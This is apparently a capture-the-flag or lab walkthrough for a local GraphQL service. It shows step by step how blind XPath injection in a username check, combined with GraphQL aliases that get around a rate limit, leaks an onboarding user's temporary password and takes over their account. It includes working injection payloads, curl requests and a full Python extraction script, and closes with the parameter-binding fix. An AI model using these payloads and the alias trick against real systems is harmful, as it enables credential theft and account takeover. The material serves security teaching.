# GQL-04 · Workplace GraphQL: aliases past a request limit

**Goal:** activate Patrick OConnell's account (ONB-0410, username `p.oconnell`) with the per-reset temporary password.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** GraphQL, `http://127.0.0.1:8780/graphql`.

1. Get an API token, and read the schema (introspection is on). `usernameAvailable(username: String!): Boolean!`
   is "limited to 10 requests a minute for each caller"; `activateAccount(input: ActivateAccountInput!)` takes
   `username`, `temporaryPassword` and `newPassword` and needs no sign-in.

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Aliases ask the same field several times in one request. Save as `check.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "{ a: usernameAvailable(username: \"jordan.reyes\") b: usernameAvailable(username: \"p.oconnell\") c: usernameAvailable(username: \"new.starter\") }"}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @check.json http://127.0.0.1:8780/graphql
   ```

   `a` and `b` are `false` (an account, and Patrick's onboarding request); `c` is `true`.
3. A quote changes the answer: `x' or ('a'='a') or 'a'='b` is taken (`false`), `x' or ('a'='b') or 'a'='b` is free
   (`true`). The check is
   `boolean(/directory/accounts/account[username='{u}'] | /directory/onboarding/request[username='{u}'])`, so
   `x' or (CONDITION) or 'a'='b` answers `false` exactly when CONDITION is true. For example
   `string-length(/directory/onboarding/request[username='p.oconnell']/temporary-password) = 8` is true.
4. The limit is the obstacle: a binary search needs about 5 requests a character, 40 for the password, and only 10
   requests a minute are allowed. But the limit counts requests, and one request may hold up to 60 aliases
   (more fail with `TOO_MANY_ALIASES`). The questions only have to be independent: a character is one of 32
   symbols, so the 5 bits of its index in the alphabet identify it. With
   `INDEX = string-length(substring-before('abcdefghijkmnpqrstuvwxyz23456789', substring(…/temporary-password,n,1)))`, bit k is
   `floor(INDEX div 2^k) mod 2 = 1` (XPath has no power operator: write 1, 2, 4, 8 and 16). 8 characters × 5 bits =
   40 aliases, in one request:

   ```python
   import json, urllib.request
   TOKEN = "…"
   ALPHABET = "abcdefghijkmnpqrstuvwxyz23456789"
   PW = "/directory/onboarding/request[username='p.oconnell']/temporary-password"
   fields = []
   for n in range(1, 9):
       index = f"string-length(substring-before('{ALPHABET}', substring({PW},{n},1)))"
       for k in range(5):
           username = f"x' or (floor({index} div {2 ** k}) mod 2 = 1) or 'a'='b"
           fields.append(f"c{n}b{k}: usernameAvailable(username: {json.dumps(username)})")
   body = json.dumps({"query": "{ " + " ".join(fields) + " }"}).encode()
   req = urllib.request.Request("http://127.0.0.1:8780/graphql", body, headers={
       "Authorization": "Bearer " + TOKEN, "Content-Type": "application/json"})
   data = json.load(urllib.request.urlopen(req))["data"]
   # taken (false) means the bit is 1
   print("".join(ALPHABET[sum(2 ** k for k in range(5) if data[f"c{n}b{k}"] is False)] for n in range(1, 9)))
   ```

5. Activate the account with the password (no token needed). Save as `activate.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/json

   {"query": "mutation ($input: ActivateAccountInput!) { activateAccount(input: $input) { id username displayName startDate } }",
    "variables": {"input": {"username": "p.oconnell", "temporaryPassword": "<password>", "newPassword": "Correct-Horse-2026"}}}
   ```

   ```bash
   curl -s -H 'Content-Type: application/json' --data @activate.json http://127.0.0.1:8780/graphql
   ```

   The response is Patrick OConnell's new account. The lab is solved.
6. The patched build checks the username's format and binds it as `$u`: every payload answers `false`, true or not.
